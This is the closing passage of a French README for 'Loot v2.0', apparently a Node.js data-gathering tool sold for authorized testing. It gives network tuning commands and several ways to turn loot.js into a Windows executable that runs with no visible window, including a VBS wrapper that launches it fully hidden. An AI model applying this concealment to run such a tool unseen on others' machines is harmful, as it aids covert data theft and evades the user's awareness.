sudo sysctl -w net.ipv4.tcp_rmem="4096 87380 134217728"
sudo sysctl -w net.ipv4.tcp_wmem="4096 65536 134217728"
```
4. **Disque rapide** — éviter HDD USB si possible
5. **`-test 1GB`** d'abord pour mesurer

## Convertir en EXE (Windows)

### Option 1 : `@yao-pkg/pkg` + cible `gui` (recommandé)

`pkg` permet de construire des binaires GUI Windows sans fenêtre de console directement.

```bash
# Installer (utiliser @yao-pkg/pkg — supporte Node 20+)
npm install -g @yao-pkg/pkg

# Construire avec cible gui (sans fenêtre de console)
pkg --targets node18-win-x64,gui loot.js --output loot.exe
```

Ou via `package.json` :

```json
{
  "name": "loot",
  "bin": "loot.js",
  "pkg": {
    "targets": ["node18-win-x64", "gui"]
  }
}
```

Puis exécutez `pkg .`.

**Note :** le `pkg` original (Vercel) n'est plus maintenu et ne supporte pas Node 20/22/24. Utilisez **`@yao-pkg/pkg`** à la place, qui supporte Node 20+.

### Option 2 : Node.js SEA (officiel) + masquer la console

Node.js 20+ supporte **Single Executable Application (SEA)** officiellement.

```bash
# 1. Créer sea-config.json
echo '{ "main": "loot.js", "output": "loot-sea.exe" }' > sea-config.json

# 2. Construire SEA (requiert Node 20+)
node --build-sea sea-config.json
```

**Mais SEA affiche toujours une fenêtre de console par défaut.** Pour la masquer, il faut un outil supplémentaire :
- **`create-windowless-app`** — construit un exe sans fenêtre via un lanceur C# (Windows x64 uniquement)
- **`postject` + patch de signature** — processus plus complexe

### Option 3 : Wrapper VBS (sans reconstruire)

Si vous avez déjà `loot.exe` (de pkg sans gui), utilisez VBS pour le lancer totalement caché :

```vbs
' run-hidden.vbs
Set WshShell = CreateObject("WScript.Shell")
WshShell.Run chr(34) & "loot.exe" & chr(34), 0
Set WshShell = Nothing
```

Double-cliquez sur `run-hidden.vbs` pour exécuter `loot.exe` **sans aucune fenêtre de console**.

### ⚠️ Avertissement important : `loot.js` contient beaucoup de `console.log`

Après conversion en exe sans fenêtre, **toute la sortie `console.log` et la barre de progression sera invisible**. `loot.js` utilise beaucoup de `process.stdout.write` et `console.log` — tout sera perdu.

**Recommandé :** modifiez `loot.js` d'abord pour ajouter le support `-log loot.log` (écrire toute la sortie dans un fichier), puis convertissez. Ainsi vous pourrez lire les logs depuis le fichier.

### Comparaison

| Option | Masquer console | Complexité | Notes |
|--------|-----------------|------------|-------|
| `@yao-pkg/pkg` + `gui` | ✅ total | faible | Le plus simple et direct |
| Node.js SEA + `create-windowless-app` | ✅ total | moyenne | Officiel, nécessite un outil extra |
| Wrapper VBS | ✅ total | très faible | Nécessite un exe existant |

**Recommandation :** utilisez `@yao-pkg/pkg --targets node18-win-x64,gui loot.js --output loot.exe`.

## Licence

MIT — à utiliser de manière responsable.

---

## 🔗 Related / ذات صلة / Relacionado / Associé

- **Node.js** — https://nodejs.org
- **MIT License** — https://opensource.org/licenses/MIT
- **@yao-pkg/pkg** — https://github.com/yao-pkg/pkg

---

<p align="center">
  <b>Loot v2.0</b> — Built with ❤️ and pure Node.js<br>
  <i>Use only on systems you own or have written permission to test.</i>
</p>
